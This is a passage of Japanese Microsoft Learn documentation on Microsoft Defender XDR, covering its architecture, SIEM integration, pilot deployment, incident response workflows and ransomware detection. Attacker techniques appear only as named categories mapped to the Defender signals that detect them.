| Microsoft Defender for Office 365 | メール メッセージ、リンク (URL)、コラボレーション ツールによってもたらされる悪意のある脅威からorganizationを保護します。 | [Office 365のMicrosoft Defender - Office 365](https://learn.microsoft.com/ja-jp/defender-office-365/defender-for-office-365-whats-new) |
| Microsoft Defender for Endpoint（エンドポイント用マイクロソフトディフェンダー） | デバイス保護、侵害後の検出、自動調査、推奨される対応のための統合プラットフォーム。 | [Microsoft Defender for Endpoint - Windows セキュリティ](https://learn.microsoft.com/ja-jp/defender-endpoint/microsoft-defender-endpoint) |
| Microsoft Defender for Cloud Apps（クラウドアプリを守るマイクロソフトのセキュリティサービス） | 包括的なクロス SaaS ソリューションにより、深い可視性、強力なデータ制御、および強化された脅威保護がクラウド アプリにもたらされます。 | [Defender for Cloud Apps とは](https://learn.microsoft.com/ja-jp/cloud-app-security/what-is-cloud-app-security) |
| Microsoft Entra ID 保護 | 何十億ものサインイン試行からのリスク データを評価し、このデータを使用してテナントへの各サインインのリスクを評価します。 このデータは、条件付きアクセス ポリシーの構成方法に応じて、アカウント アクセスを許可または禁止するために、Microsoft Entra IDによって使用されます。 Microsoft Entra ID 保護はMicrosoft Defenderとは別物で、Microsoft Entra ID P2ライセンスに含まれています。 | [Identity Protection とは](https://learn.microsoft.com/ja-jp/azure/active-directory/identity-protection/overview-identity-protection) |

この図は、Microsoft Defender XDR コンポーネントのアーキテクチャと統合を示しています。

[Image: Microsoft Defender XDRのアーキテクチャの概要を示す図。]

この図について:

- Microsoft Defenderは、すべてのDefenderコンポーネントからの信号を統合してドメイン間でXDRを提供します。 これには、統合インシデント キュー、攻撃を停止するための自動応答、自己修復 (侵害されたデバイス、ユーザー ID、メールボックスの場合)、クロス脅威ハンティング、脅威分析が含まれます。
- Microsoft Defender for Office 365 は、電子メール メッセージ、リンク (URL) や共同作業ツールによって生じる悪意のある脅威から組織を保護します。 これらの活動から生じる信号をMicrosoft Defenderと共有しています。 [すべてのクラウド メールボックスの組み込みのセキュリティ機能](https://learn.microsoft.com/ja-jp/defender-office-365/eop-about) が統合され、受信メールと添付ファイルをエンドツーエンドで保護できます。
- Microsoft Defender for Identityは、AD FS と AD CS を実行している AD DS ドメイン コントローラーとサーバーから信号を収集します。 これらのシグナルを使用してハイブリッド ID 環境を保護します。これには、侵害されたアカウントを使用してオンプレミス環境内のワークステーション間を横方向に移動するハッカーからの保護が含まれます。
- Microsoft Defender for Endpoint は、組織によって管理されているデバイスからシグナルを収集し、それらのデバイスを保護します。
- Microsoft Defender for Cloud Appsは、organizationによるクラウド アプリの使用からシグナルを収集し、承認されたクラウド アプリと承認されていないクラウド アプリの両方を含む、IT 環境とこれらのアプリの間を流れるデータを保護します。
- Microsoft Entra ID 保護 は、何十億ものサインイン試行のリスク データを評価し、このデータを使用してテナントへの各サインインのリスクを評価します。 このデータは、[条件付きアクセス ポリシー](https://learn.microsoft.com/ja-jp/security/zero-trust/zero-trust-identity-device-access-policies-overview)の条件と制限に基づいてアカウント アクセスを許可または禁止するために、Microsoft Entra IDによって使用されます。 Microsoft Entra ID 保護はMicrosoft Defenderとは別物で、Microsoft Entra ID P2ライセンスに含まれています。

#### Microsoft DefenderのコンポーネントとSIEM統合

Microsoft Defender XDR コンポーネントをMicrosoft Sentinelまたは汎用セキュリティ情報およびイベント管理 (SIEM) サービスと統合して、接続されたアプリからのアラートとアクティビティを一元的に監視できます。

[Image: SIEM との統合Microsoft Defender XDR示す図。]

Microsoft Sentinelは、SIEM とセキュリティ オーケストレーション、自動化、応答 (SOAR) 機能を提供するクラウドネイティブ ソリューションです。 Microsoft SentinelコンポーネントとMicrosoft Defender XDRコンポーネントを組み合わせることで、組織が最新の攻撃から防御するのに役立つ包括的なソリューションが提供されます。

Microsoft Sentinelには、Microsoft Defender コンポーネント用のコネクタが含まれています。 これにより、クラウド アプリの可視性を高めるだけでなく、サイバー脅威を特定して対処し、データの移動方法を制御するための高度な分析を取得することもできます。 詳細については、「[Microsoft DefenderおよびMicrosoft Sentinel統合の概要](https://learn.microsoft.com/ja-jp/azure/sentinel/microsoft-365-defender-sentinel-integration)」および[「Microsoft Sentinel・Microsoft Defenderの統合ステップ](https://learn.microsoft.com/ja-jp/azure/sentinel/connect-microsoft-365-defender?tabs=MDE)」をご覧ください。

Microsoft Sentinelの SOAR (Microsoft Sentinel GitHub リポジトリのプレイブックへのリンクを含む) の詳細については、「[Microsoft Sentinelのプレイブックを使用して脅威の対応を自動化する](https://learn.microsoft.com/ja-jp/azure/sentinel/automate-responses-with-playbooks)」を参照してください。

サード パーティの SIEM システムとの統合の詳細については、「 [汎用 SIEM 統合](https://learn.microsoft.com/ja-jp/cloud-app-security/siem)」を参照してください。

### Microsoft Defender XDRとサイバー セキュリティ攻撃の例

この図は、一般的なサイバー攻撃とその検出と修復に役立つMicrosoft Defender XDRのコンポーネントを示しています。

[Image: サイバー セキュリティ攻撃のさまざまな試みを示す図。]

サイバー攻撃は、組織内の従業員の受信トレイに届くフィッシングメールから始まり、その従業員が気づかないうちにメールの添付ファイルを開いてしまいます。 この添付ファイルはマルウェアをインストールします。これは、機密データの盗難につながる可能性のある一連の攻撃の試行につながる可能性があります。

この図について:

- Office 365のMicrosoft Defenderの一部である**すべてのクラウド メールボックスの組み込みのセキュリティ機能は**、フィッシングメールを検出し、Exchange メール フロー ルール (トランスポート ルールとも呼ばれます) を使用して、ユーザーの受信トレイに届かないことを確認できます。
- **Defender for Office 365**では、安全な添付ファイルを使用して添付ファイルをテストし、有害であると判断するため、到着したメールはユーザーが操作できないか、ポリシーによってメールがまったく届かないようにします。
- **Defender for Endpoint** は、組織で管理されているデバイスにおいて悪用されるおそれのある、デバイスおよびネットワークの脆弱性を検出します。
- **Defender for Identity は、** 特権のエスカレーションやリスクの高い横移動など、オンプレミスのユーザー アカウントの突然の変更をメモします。 また、セキュリティ チームによる修正のために、制約のない Kerberos 委任などの簡単に悪用された ID の問題についても報告します。
- **Microsoft Defender for Cloud Apps**は、旅行不可能、資格情報へのアクセス、異常なダウンロード、ファイル共有、メール転送アクティビティなどの異常な動作を検出し、セキュリティ チームに報告します。

### Microsoft Defenderのパイロットおよび展開プロセス

Microsoft では、Microsoft 365 Defender のコンポーネントを次の順序で有効にすることをお勧めします。

[Image: Microsoft Defender XDRのパイロットとデプロイ プロセスを示す図。]

| 段階 | リンク |
| --- | --- |
| A. パイロットを開始する | 試験運用を開始 |
| B. Microsoft Defenderコンポーネントのパイロットおよび展開 | - [Defender for Identity をパイロットして展開する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-identity) - [Defender for Office 365をパイロットして展開する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-office-365) - [Defender for Endpoint の試験導入と展開](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-endpoint) - [Microsoft Defender for Cloud Apps を試験導入してデプロイする](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-cloud-apps) |
| C. 脅威の調査と対応 | [インシデントの調査と対応を実践する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-investigate-respond) |

この順序は、機能のデプロイと構成に通常必要な作業量に基づいて、機能の価値を迅速に活用するように設計されています。 たとえば、Defender for Office 365は、Defender for Endpoint にデバイスを登録するよりも短い時間で構成できます。 ビジネス ニーズに合わせてコンポーネントに優先順位を付けます。

### パイロットを開始する

Microsoft では、Microsoft 365 の既存の運用サブスクリプションでパイロットを開始して、すぐに実際の分析情報を得て、Microsoft 365 テナントの現在の脅威に対して動作するように設定を調整することをお勧めします。 経験を積み、プラットフォームに慣れた後は、各コンポーネントの使用を一度に 1 つずつ完全なデプロイに拡張するだけです。

もう一つの方法は、[Microsoft Defenderのトライアルラボ環境をセットアップ](https://learn.microsoft.com/ja-jp/defender-xdr/setup-m365deval)することです。 ただし、この環境では、運用中の Microsoft 365 テナントに対する脅威や攻撃などの実際のサイバーセキュリティ情報は表示されません。また、この環境から運用テナントにセキュリティ設定を移動することはできません。

#### Microsoft 365 E5試用版ライセンスの使用

Microsoft 365 E5を持っていないし、パイロットのMicrosoft 365 E5試用版ライセンスを活用する場合:

1. 既存の Microsoft 365 テナント管理ポータルにサインインします。
2. ナビゲーション メニューから [ **サービスの購入** ] を選択します。
3. [Office 365] セクションで、[Office 365 E5 ライセンス] で **[詳細**] を選択します。

    [Image: Microsoft Defender ポータルの [詳細] ボタンのスクリーンショット。]
4. **[無料試用版の開始]** を選択します。

    [Image: Microsoft Defender ポータルの [無料試用版の開始] ボタンのスクリーンショット。]
5. 要求を確認し、[ **今すぐ試す**] を選択します。

    [Image: Microsoft Defender ポータルの [今すぐ試す] ボタンのスクリーンショット。]

既存の運用テナントでMicrosoft 365 E5試用版ライセンスを使用するパイロットでは、試用版の有効期限が切れ、同等のライセンスを購入したときに、セキュリティ設定と方法を保持できます。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/plan-incident-response"} -->
## Microsoft Defender ポータルでインシデント対応ワークフローを計画する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/plan-incident-response
- Summary: Microsoft Defenderポータルで、トリアージ、調査、封じ込め、解決、事後レビューを含むインシデント対応ワークフローを計画します。

Note

インシデントケースは、Microsoft Defenderポータルでのインシデント管理に推奨される経験です。 レガシーインシデント体験は引き続き利用可能です。 この記事では、インシデントケースとレガシーインシデント体験の両方に適用されるインシデント対応のワークフローガイダンスを提供します。

Microsoft Defenderポータルでは、セキュリティインシデントに関連するアラートや調査コンテキストを統合し、セキュリティ運用チームが潜在的な攻撃を理解し、管理し、対応できるようにします。

この記事では、インシデントのトリアージ、調査、封じ込め、解決、レビューのためのワークフローガイダンスを提供します。 また、対応活動をレスポンダーの経験レベルやセキュリティチームの役割にマッピングします。

### Microsoft Defender ポータルでのインシデント対応ワークフローの例

Microsoft Defender ポータルでインシデントに対応するためのワークフローの例を次に示します。

[Image: Microsoft Defender ポータルのインシデントレスポンスワークフローの例。]

継続的に、最優先度の高いインシデントを特定し、分析と解決に備え、対応準備を整えましょう。

[自動化ルール](https://learn.microsoft.com/ja-jp/defender-xdr/siem-defender-create-automation-rules)を使って、生成されたインシデントを自動的にトリアージ、管理、または対応できます。

独自のプロセスに対して、次のインシデント対応ワークフローのステージとアクションを検討します。

| 段階 | アクション |
| --- | --- |
| トリアージし、インシデントの優先順位をつけましょう。 | インシデントの重大度、優先度、影響を受けた資産、関連アラート、利用可能なコンテキストを確認してください。 即時の対応、エスカレーション、または継続的な監視が必要なインシデントを特定しましょう。 詳細については、[Microsoft Defenderポータルの「インシデントケースの優先順位](https://learn.microsoft.com/ja-jp/defender-xdr/prioritize-incident-cases)付け」をご覧ください。 |
| 事件を調査し分析してください。 | 攻撃のストーリー、アラート、影響を受けた資産、証拠、自動調査、関連活動を確認し、範囲、影響、推奨される対応策を理解しましょう。 詳細については、[Microsoft Defenderポータルの「インシデントケースを調査](https://learn.microsoft.com/ja-jp/defender-xdr/investigate-incident-cases)する」をご覧ください。 |
| 脅威を封じ込めて根絶する。 | 追加の影響を減らし、脅威を取り除くための対応行動を講じましょう。 例えば、侵害されたユーザーを無効化したり、影響を受けたデバイスを隔離したり、悪意のあるIPアドレスをブロックしたり、修復措置を承認したりします。 詳細については、「[Microsoft Defender XDRでの自動調査と対応](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-autoir)」を参照してください。 |
| 影響を受けた資源を回収しましょう。 | 影響を受けたユーザー、デバイス、ワークロード、その他のテナントリソースを信頼できる状態に復元します。 脅威がもはや有効でないことを確認しましょう。 |
| 事件を解決するか、閉鎖するか。 | 結果、分類、決定、対応行動、解決の詳細を記録してください。 必要なタスクや引き継ぎが完了していることを確認してください。 詳細については、[Microsoft Defenderポータルの「インシデントケース管理](https://learn.microsoft.com/ja-jp/defender-xdr/manage-incident-cases)」をご覧ください。 |
| プロセスを見直し、改善しましょう。 | 何が起こったのか、どのような対応が取られたのか、何が改善できるのかを振り返りましょう。 ワークフロー、プレイブック、ポリシー、自動化ルール、検出機能、セキュリティ設定を必要に応じて更新してください。 詳細については、 [インシデント対応プレイブック](https://learn.microsoft.com/ja-jp/security/operations/incident-response-playbooks)をご覧ください。 |

Microsoft製品全体のインシデント対応に関する詳細は、[インシデント対応の概要](https://learn.microsoft.com/ja-jp/security/operations/incident-response-overview)をご覧ください。

### 初期インシデント管理タスクを計画する

以下のガイダンスを用いて、チームの経験レベルやセキュリティ運用の役割に基づいて初期のインシデント管理タスクを計画してください。

#### レスポンダーエクスペリエンスレベルを評価する

セキュリティ分析とインシデント対応には、次のエクスペリエンス レベルのガイダンスを使用します。

| Level | Guidance |
| --- | --- |
| **を新しい** にする | まずはガイド付きワークフローとインシデントの優先順位付けから始めましょう。 どのインシデントに対応が必要かを確認し、責任を割り当て、行動を記録し、調査経験を活かしてアラート、資産、証拠、推奨される対応行動を理解しましょう。 |
| **経験あり** | フィルター、インシデントコンテキスト、調査詳細、自動化結果、関連する脅威インテリジェンスを用いて対応の優先順位をつけましょう。 インシデント作業の管理、影響を受けた機関の調査、封じ込めおよび修復の実施、成果の記録。 |
| **詳細** | 高度なハンティング、脅威分析、インシデント対応プレイブック、自動化を活用して、複雑なインシデントを調査し、関連活動を特定し、検知を改善し、対応プロセスを洗練させましょう。 |

#### セキュリティ チーム ロール別にタスクを定義する

セキュリティ チームには、次のロールベースのガイダンスを使用します。

| Role | Guidance |
| --- | --- |
| インシデント レスポンダー (階層 1) | インシデントのトリアージ、優先項目の特定、所有権の割り当て、状況と深刻度の更新、タグやコメントの追加、標準対応手順の遵守、必要に応じてエスカレーションを行います。 |
| セキュリティ調査員またはアナリスト (階層 2) | インシデントの調査、アラートや証拠の確認、影響を受けた資産の分析、自動調査結果の検証、封じ込めや修復措置の実施、調査結果の文書化。 |
| 高度なセキュリティ アナリストまたは脅威ハンター (階層 3) | 複雑または影響の大きいインシデントを調査し、高度なハンティングや脅威分析を活用し、関連活動を特定し、検知を改善し、インシデント対応のプレイブックを更新します。 |
| SOC マネージャー | 対応ワークフロー、所有モデル、エスカレーション経路、サービスレベル期待、インシデント後のレビュープロセスを定義します。 インシデントの傾向を見直し、運用準備態勢を向上させましょう。 |
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/playbook-detecting-ransomware-m365-defender"} -->
## Microsoft Defenderによる人間操作のランサムウェア攻撃の検出 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/playbook-detecting-ransomware-m365-defender
- Summary: この記事では、Microsoft Defender ポータルを使用した新規または進行中の人間が操作するランサムウェア攻撃の事前検出について説明します

注:

Microsoft Defender XDR を体験してみませんか? [Microsoft Defender XDR の評価とパイロット](https://learn.microsoft.com/ja-jp/defender-xdr/eval-overview?ocid=cx-docs-MTPtriallab)の方法についての詳細情報。

ランサムウェアは、ファイルやフォルダーを破棄または暗号化し、重要なデータへのアクセスを防いだり、重要なビジネス システムを中断したりする強要攻撃の一種です。 ランサムウェアには次の 2 種類があります。

- コモディティ ランサムウェアは、フィッシングやデバイス間に広がり、身代金を要求する前にファイルを暗号化するマルウェアです。
- 人間が操作するランサムウェアは、複数の攻撃方法を使用するアクティブなサイバー犯罪者による計画的かつ協調的な攻撃です。 多くの場合、既知の手法やツールを使用して、organizationに侵入し、強要する価値のある資産やシステムを見つけ、身代金を要求します。 ネットワークを侵害すると、攻撃者は、暗号化または強要できる資産とシステムの偵察を実行します。 攻撃者は身代金を要求する前に、データを暗号化または流出させます。

この記事では、次のセキュリティ サービス用の拡張検出および応答 (XDR) ソリューションである Microsoft Defender ポータルを使用した、新規または進行中の人間が操作するランサムウェア攻撃の事前検出について説明します。

- Microsoft Defender for Endpoint（エンドポイント用マイクロソフトディフェンダー）
- Microsoft Defender for Office 365
- Microsoft Defender for Identity
- Microsoft Defender for Cloud Apps (アプリ ガバナンス アドオンを含む)
- Microsoft Entra ID 保護
- Microsoft Defender for IoT
- Microsoft 365 Business Premium
- Microsoft Defender for Business

ランサムウェア攻撃の防止については、「 [ランサムウェア防止の迅速な展開 - フェーズ 3: 侵入を困難にする」を](https://learn.microsoft.com/ja-jp/security/ransomware/protect-against-ransomware-phase3)参照してください。

### プロアクティブ検出の重要性

通常、人間が操作するランサムウェアはアクティブな攻撃者によって実行され、最も貴重なデータやシステムにリアルタイムで侵入して検出する手順を実行している可能性があるため、ランサムウェア攻撃の検出に要する時間が重要です。

身代金前活動が迅速に検出されると、重大な攻撃の可能性が低下します。 身代金前ステージには、通常、初期アクセス、偵察、資格情報の盗難、横移動、永続化という手法が含まれます。 これらの手法は、最初は無関係に見え、多くの場合、レーダーの下を飛ぶことができます。 これらの手法が身代金の段階につながる場合は、多くの場合、手遅れになります。 Microsoft Defenderは、これらの小さく一見無関係なインシデントを、より大きなランサムウェアキャンペーンの一部である可能性があると特定するのに役立ちます。

- 身代金前の段階で検出されると、感染したデバイスやユーザー アカウントの分離などの小規模な軽減策を使用して、攻撃を中断および修復できます。
- ファイルの暗号化に使用されるマルウェアが展開されている場合など、検出が後の段階で行われる場合は、ダウンタイムを引き起こす可能性のあるより積極的な修復手順を使用して、攻撃を中断して修復する必要があります。

ランサムウェア攻撃に対応すると、ビジネス操作の中断が発生する可能性があります。 ランサムウェア攻撃の最終段階は、多くの場合、主要なリスクを伴う攻撃者によるダウンタイムか、ネットワークの安全性を確保し、完全に調査する時間を提供するための制御されたダウンタイムのどちらかを選択します。 身代金の支払いはお勧めしません。 ランサムウェア復号化キーを取得するためにサイバー犯罪者に支払うと、暗号化されたデータが復元される保証はありません。 [「ランサムウェアの応答 - Microsoft セキュリティ ブログ](https://www.microsoft.com/security/blog/2019/12/16/ransomware-response-to-pay-or-not-to-pay/)」を参照してください。

ランサムウェア攻撃の影響と、検出なしとプロアクティブな検出と対応に対応する時間の質的な関係を次に示します。

[Image: この図は、ランサムウェア攻撃の影響と、検出なしの場合とプロアクティブな検出および対応を行う場合の対応時間との定性的な関係を示しており、対応が速いほどビジネスへの影響が小さくなることを表しています。]

#### 一般的なマルウェア ツールと手法を使用したプロアクティブな検出

多くの場合、人間が操作するランサムウェア攻撃者は、既知の、フィールドでテストされたマルウェアの戦術、手法、ツール、およびフィッシング、ビジネス メール侵害 (BEC)、資格情報の盗難などの手順を使用します。 セキュリティ アナリストは、攻撃者が一般的なマルウェアやサイバー攻撃の手法をどのように使用して組織内に侵入の足がかりを築くのかを把握し、理解しておく必要があります。

ランサムウェア攻撃が一般的なマルウェアの使用を開始する方法の例については、次のリソースを参照してください。

- [人が操作するランサムウェア攻撃:予防可能な災害](https://www.microsoft.com/security/blog/2020/03/05/human-operated-ransomware-attacks-a-preventable-disaster/)
- [Microsoft Defender ポータルのランサムウェア脅威分析レポート](https://sip.security.microsoft.com/threatanalytics3?page_size=30&amp;filters=tags%3DRansomware&amp;ordering=-lastUpdatedOn&amp;fields=displayName,alertsCount,impactedEntities,exposureLevel,MisconfiguredDevices,VulnerableDevices,reportType,createdOn,lastUpdatedOn,tags,flag)

身代金前のマルウェア、ペイロード、アクティビティに精通していることは、アナリストが攻撃の後の段階を防ぐために何を探すべきかを知るのに役立ちます。

### 人が操作するランサムウェア攻撃の戦術

人間が操作するランサムウェアは既知の攻撃手法とツールを使用できるため、アナリストの既存の攻撃手法とツールに関する理解と経験は、焦点を絞ったランサムウェア検出プラクティスのために SecOps チームを準備する際に貴重な資産になります。

#### 攻撃の戦術と方法

次の [MITRE ATT&CK](https://attack.mitre.org/tactics/enterprise/) 戦術でランサムウェア攻撃者が使用する一般的な手法とツールを次に示します。

初期アクセス:

- RDP ブルート フォース
- 脆弱なインターネット接続システム
- 弱いアプリケーション設定
- フィッシング詐欺メール

資格情報の盗難:

- Mimikatz
- LSA シークレット
- 資格情報保管庫
- プレーンテキストの資格情報
- サービス アカウントの悪用

ラテラルムーブメント:

- コバルトストライキ
- WMI
- 管理ツールの悪用
- PsExec

永続 化：

- 新しいアカウント
- GPO の変更
- シャドウ IT ツール
- タスクをスケジュールする
- サービス登録

防御回避:

- セキュリティ機能の無効化
- ログ ファイルの消去
- 攻撃成果物ファイルの削除
- 変更されたファイルのタイムスタンプをリセットする

流出:

- 機密データの流出影響 (財務レバレッジ):
- 所定の場所とバックアップ内のデータの暗号化
- 現行環境上のデータおよびバックアップの削除。これには、前段階の不正持ち出しが伴う可能性があります
- 流出した機密データの公開漏えいの脅威

#### 確認すべき点

セキュリティ アナリストにとっての課題は、機密データや重要なシステムを強要することを目標に、アラートが大規模な攻撃チェーンの一部である場合を認識することです。 たとえば、検出されたフィッシング攻撃は次のようになります。

- 組織の財務部門に所属する人物の電子メールを監視するための単発の攻撃。
- 侵害されたユーザー アカウント資格情報を使用してユーザー アカウントで使用可能なリソースを検出し、より高いレベルの特権とアクセス権を持つ他のユーザー アカウントを侵害する攻撃チェーンの身代金前部分。

このセクションでは、セキュリティ分析のために複数の関連アラートで構成されるアラートとインシデントを作成する、中央のMicrosoft Defender ポータルに送られる一般的な攻撃フェーズと方法とシグナル ソースについて説明します。 場合によっては、攻撃データを表示する代替のセキュリティ ポータルがあります。

##### エントリを取得するための初期攻撃

攻撃者がユーザー アカウント、デバイス、またはアプリを侵害しようとしています。

| 攻撃方法 | 信号源 | 代替セキュリティ ポータル |
| --- | --- | --- |
| RDP ブルート フォース | Defender for Endpoint（ディフェンダー フォー エンドポイント） | Defender for Cloud Apps（クラウドアプリケーション用ディフェンダー） |
| 脆弱なインターネット接続システム | Windows セキュリティ機能、サーバーのMicrosoft Defender |  |
| 弱いアプリケーション設定 | Defender for Cloud Apps、アプリ ガバナンス アドオン付き Defender for Cloud Apps | Defender for Cloud Apps（クラウドアプリケーション用ディフェンダー） |
| 悪意のあるアプリアクティビティ | Defender for Cloud Apps、アプリ ガバナンス アドオン付き Defender for Cloud Apps | Defender for Cloud Apps（クラウドアプリケーション用ディフェンダー） |
| フィッシング詐欺メール | Office 365 用ディフェンダー |  |
| Microsoft Entra アカウントに対するパスワード スプレー | Defender for Cloud Appsを使用したMicrosoft Entra ID保護 | Defender for Cloud Apps（クラウドアプリケーション用ディフェンダー） |
| オンプレミス アカウントに対するパスワード スプレー | Microsoft Defender for Identity |  |
| デバイス侵害 | Defender for Endpoint（ディフェンダー フォー エンドポイント） |  |
| 資格情報の盗用 | Microsoft Defender for Identity |  |
| 特権のエスカレーション | Microsoft Defender for Identity |  |

##### 通常時の行動に、最近急激な変化が見られる

攻撃者は、侵害する追加のエンティティを調査しようとしています。

| スパイク カテゴリ | 信号源 | 代替セキュリティ ポータル |
| --- | --- | --- |
| サインイン: 多数の失敗した試行、短期間の複数のデバイスへのログオンの試行、複数の初回ログオンなど。 | Defender for Cloud Apps および Microsoft Defender for Identity による Microsoft Entra ID の保護 | Defender for Cloud Apps（クラウドアプリケーション用ディフェンダー） |
| 最近アクティブなユーザー アカウント、グループ、コンピューター アカウント、アプリ | Defender for Cloud Apps (Microsoft Entra ID)、Defender for Identity (Active Directory Domain Services [AD DS]) を使用したMicrosoft Entra ID保護 | Defender for Cloud Apps（クラウドアプリケーション用ディフェンダー） |
| データ アクセスなどの最近のアプリ アクティビティ | アプリ ガバナンス アドオンを使用したDefender for Cloud Appsを持つアプリ | Defender for Cloud Apps（クラウドアプリケーション用ディフェンダー） |

##### 新しいアクティビティ

攻撃者は、新しいエンティティを作成して、その範囲をさらに広げる、マルウェア エージェントをインストールする、または検出を回避しています。

| アクティビティ | 信号源 | 代替セキュリティ ポータル |
| --- | --- | --- |
| インストールされている新しいアプリ | アプリ ガバナンス アドオンを使用したDefender for Cloud Apps | Defender for Cloud Apps（クラウドアプリケーション用ディフェンダー） |
| 新しいユーザー アカウント | Microsoft Entra ID 保護 | Defender for Cloud Apps（クラウドアプリケーション用ディフェンダー） |
| ロールの変更 | Microsoft Entra ID 保護 | Defender for Cloud Apps（クラウドアプリケーション用ディフェンダー） |

##### 疑わしい動作

攻撃者は機密情報をダウンロードし、ファイルを暗号化し、またはその他の方法で組織の資産を収集したり損傷を与えたりしています。

| 動作 | 信号源 |
| --- | --- |
| マルウェアが複数のデバイスに拡散される | Defender for Endpoint（ディフェンダー フォー エンドポイント） |
| リソーススキャン | Defender for Endpoint、Defender for Identity |
| メールボックス転送ルールの変更 | Office 365 用ディフェンダー |
| メールやクラウドアプリを通じたデータ流出 | Defender for Office 365, Defender for Cloud Apps |
| エンドポイントでのファイル暗号化 | Defender for Endpoint（ディフェンダー フォー エンドポイント） |

-\*敵対者によるセキュリティの無効化を監視\*\* – これは多くの場合、人間が操作するランサムウェア（HumOR）の攻撃チェーンの一部であるため

- **イベント ログのクリア** – 特にセキュリティ イベント ログと PowerShell 運用ログ
- **セキュリティ ツール/コントロールの無効化** (一部のグループに関連付けられている)

### Microsoft Defender ポータルを使用してランサムウェア攻撃を検出する

Microsoft Defender ポータルでは、検出、影響を受ける資産、実行された自動アクション、および関連する証拠に関する情報を一元的に表示できます。

- インシデント キュー。攻撃の関連アラートをグループ化して、攻撃スコープ全体、影響を受ける資産、自動修復アクションを提供します。
- アラートキューで、Microsoft Defenderが追跡しているすべてのアラートを一覧にします。

#### インシデントとアラートのソース

Microsoft Defenderポータルは、次からの信号を一元化します。

- Microsoft Defender for Endpoint（エンドポイント用マイクロソフトディフェンダー）
- Microsoft Defender for Office 365
- Microsoft Defender for Identity
- Microsoft Defender for Cloud Apps (アプリ ガバナンス アドオンを含む)
- Microsoft Entra ID 保護
- Microsoft Defender for IoT

この表は、Microsoft Defenderの典型的な攻撃とそれに対応する信号源を一覧にしています。

| 攻撃とインシデント | 信号源 |
| --- | --- |
| クラウド ID: パスワード スプレー、多数の失敗した試行、短期間の複数のデバイスへのログオン試行、複数の初回ログオン、最近アクティブなユーザー アカウント | Microsoft Entra ID 保護 |
| オンプレミス ID (AD DS) の侵害 | アイデンティティ ディフェンダー |
| フィッシング詐欺 | Office 365 用ディフェンダー |
| 悪意のあるアプリ | Defender for Cloud Apps、アプリ ガバナンス アドオン付き Defender for Cloud Apps |
| エンドポイント (デバイス) の侵害 | Defender for Endpoint（ディフェンダー フォー エンドポイント） |
| IoT 対応デバイスの侵害 | Defender for IoT |

#### ランサムウェアで識別されたインシデントのフィルター処理

Microsoft Defenderによってランサムウェアと分類されたインシデントは、インシデントキューを簡単に絞り込むことができます。

1. Microsoft Defender ポータルのナビゲーション ペインで、**[インシデントとアラート] &gt; [インシデント]** を選択して、インシデント キューに移動します。
2. [ **フィルター] を選択します**。
3. [ **カテゴリ]** で [ **ランサムウェア**] を選択し、[ **適用**] を選択し、[ **フィルター** ] ウィンドウを閉じます。

インシデント キューの各フィルター設定により、後でリンクとして保存およびアクセスできる URL が作成されます。 これらの URL は、1 回のクリックでブックマークしたり、保存したり、必要に応じて使用したりできます。 たとえば、次のブックマークを作成できます。

- "ランサムウェア" カテゴリを含むインシデント。 対応する [リンク](https://security.microsoft.com/incidents?filters=AlertStatus%3DNew%257CInProgress,category%3Dransomware&amp;page_size=30&amp;fields=expand,name,tags,severity,investigationStates,category,impactedEntities,alertCount,serviceSource,detectionSource,firstEventTime,lastEventTime,sensitivity,status,incidentAssignment,classification,determination,rbacGroup)を次に示します。
- ランサムウェア攻撃を実行していることがわかっている、指定された **アクター** 名を持つインシデント。
- ランサムウェア攻撃で使用することが知られている、指定された **関連付けられた脅威** 名を持つインシデント。
- SecOps チームが大規模で協調的なランサムウェア攻撃の一部として知られているインシデントに使用するカスタム タグを含むインシデント。

#### ランサムウェアで識別された脅威分析レポートのフィルター処理

インシデント キュー内のインシデントのフィルター処理と同様に、ランサムウェアを含むレポートの脅威分析レポートをフィルター処理できます。

1. ナビゲーション ウィンドウで、[ **脅威分析**] を選択します。
2. [ **フィルター] を選択します**。
3. [ **脅威タグ**] で [ **ランサムウェア**] を選択し、[ **適用**] を選択し、[ **フィルター** ] ウィンドウを閉じます。

このリンクをクリックすることもできます。

多くの脅威分析レポートの **[検出の詳細** ] セクションから、脅威に対して作成されたアラート名の一覧を確認できます。

#### Microsoft Defender API

Microsoft Defender XDR API を使用して、テナント内のMicrosoft Defender XDR インシデントとアラート データに対してクエリを実行することもできます。 カスタム アプリでは、データをフィルター処理し、カスタム設定に基づいてフィルター処理し、アラートやインシデントへのリンクのフィルター処理された一覧を提供できます。これにより、そのアラートまたはインシデントに簡単にアクセスできます。 Microsoft Defender XDR[のインシデント API の一覧表示を](https://learn.microsoft.com/ja-jp/defender-xdr/api-list-incidents)参照してください。 SIEM をMicrosoft Defenderと統合することもできます。SIEM [ツールとMicrosoft Defender XDRの統合](https://learn.microsoft.com/ja-jp/defender-xdr/configure-siem-defender)に関するドキュメントを参照してください。

#### Microsoft Defender Sentinel Integration

Microsoft SentinelのMicrosoft Defenderインシデント統合により、すべてのMicrosoft DefenderインシデントをMicrosoft Sentinelにストリーミングし、両ポータル間で同期を保つことができます。 インシデントには、関連付けられているすべてのアラート、エンティティ、関連情報が含まれます。 Sentinelに入った後は、インシデントはMicrosoft Defenderと双方向同期され続け、インシデント調査において両方のポータルの利点を活用できます。 [Microsoft DefenderとMicrosoft Sentinelの連携](https://learn.microsoft.com/ja-jp/azure/sentinel/microsoft-365-defender-sentinel-integration)をご覧ください。

#### 高度なハンティングによるプロアクティブ スキャン

